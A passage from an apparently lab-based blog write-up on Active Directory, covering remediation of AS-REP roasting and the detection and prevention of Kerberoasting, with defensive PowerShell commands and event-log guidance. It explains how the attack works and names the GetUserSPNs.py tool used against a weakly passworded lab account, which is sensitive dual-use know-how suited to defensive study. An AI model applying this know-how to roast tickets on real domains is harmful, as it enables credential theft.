**2. Turn pre-authentication back on.** This is the real fix, and it makes the attack impossible against that account:

```powershell
Set-ADAccountControl -Identity <account> -DoesNotRequirePreAuth $false
```

You can also clear *Do not require Kerberos preauthentication* in the account's properties under the Account tab.

**3. If the flag has to stay,** because a legacy application needs it, compensate:
- Set a long random password (25 characters or more) so a captured response can't be cracked in practice.
- Enforce AES with `Set-ADUser <account> -KerberosEncryptionType AES128,AES256`, then reset the password so AES keys exist.
- Keep the account unprivileged and document why the exception exists.

![ADUC Brandon.Stark on DC showing PreAuth setting](/assets/images/GOAD/asrep_kerberos_preauth.png){: loading="lazy"}
*Figure 3: ADUC Brandon.Stark on DC showing PreAuth setting.*

## 5. Kerberoasting

### Summary

Kerberoasting is an attack on service accounts in Active Directory. Any authenticated domain user, however low-privileged, can ask a domain controller for a Kerberos service ticket for any account that has a Service Principal Name (SPN). Part of that ticket is encrypted with a key derived from the service account's password. The attacker saves the ticket and tries to crack it offline, so there are no failed logons, no lockouts, and no further traffic to the target. If the password is weak, the attacker recovers it and gets the service account's access, which is often privileged. Service account passwords are frequently old, set once, and never rotated, which is why this works so often.

In this lab, `GetUserSPNs.py` authenticated as `hodor` and requested tickets for every SPN account in the `north.sevenkingdoms.local` domain. Note that `hodor`'s password was the same as the username, so a single low-value account was enough to start the attack. This ties back to the brute force post.

### Detection

Kerberoasting leaves a trace on the domain controller, but only if the right auditing is on.

| | |
|---|---|
| Windows event | **4769**, a Kerberos service ticket was requested |
| Audit policy | *Advanced Audit Policy > Account Logon > Audit Kerberos Service Ticket Operations* (Success), on the DCs |
| MITRE ATT&CK | T1558.003, Steal or Forge Kerberos Tickets: Kerberoasting (Credential Access) |

Every Kerberos service ticket request logs a 4769, so the event alone isn't suspicious. These fields make it stand out:

- **Ticket Encryption Type `0x17`** means RC4, which attack tools request because it is much faster to crack than AES (`0x11` and `0x12`). Most modern domains use AES, so RC4 requests are unusual.
- **Service Name** is a user account, not `krbtgt` and not a computer account (names ending in `$`).
- **Failure Code `0x0`**, since the requests succeed.
- **Volume and source.** One account requesting tickets for many different services in a short window, from a host it doesn't normally use.

### Remediation and Prevention

**1. Find your exposure.** List every account with an SPN and how old its password is:

```powershell
Get-ADUser -Filter {ServicePrincipalName -like "*"} `
  -Properties ServicePrincipalName, PasswordLastSet, MemberOf, "msDS-SupportedEncryptionTypes" |
  Select-Object SamAccountName, PasswordLastSet, ServicePrincipalName, MemberOf, "msDS-SupportedEncryptionTypes"
```
![powershell showing AD users with SPNs](/assets/images/GOAD/kerberoastable_users.png){: loading="lazy"}
*Figure 4: Powershell Output showing AD Users with SPNs.*

Prioritize accounts that are privileged, have old passwords, or have RC4 enabled.

**2. Make the passwords uncrackable.**
- Move services to **group Managed Service Accounts (gMSAs)** where the application supports them. AD generates and rotates a very long random password automatically, which removes the cracking problem entirely.
- For accounts that must stay as normal users, set long random passwords (25 characters or more) and rotate them on a schedule.
- Apply a fine-grained password policy to service accounts to enforce length.

**3. Force AES instead of RC4.** Set the supported encryption types on each service account, then reset its password so AES keys are generated:

```powershell
Set-ADUser svc_account -KerberosEncryptionType AES128,AES256
```

The domain-wide equivalent is the GPO *Network security: Configure encryption types allowed for Kerberos*. Test first, since anything that only supports RC4 will break.

**4. Reduce what can be roasted.**
- Remove SPNs that are no longer needed (`setspn -D`).
- Never give SPNs to privileged accounts such as Domain Admins. A cracked service account should not equal domain compromise.
- Apply least privilege to every service account.


<!--end-->

## References

- [TOOL OR DOCUMENTATION LINK]
- [ANOTHER HELPFUL RESOURCE]
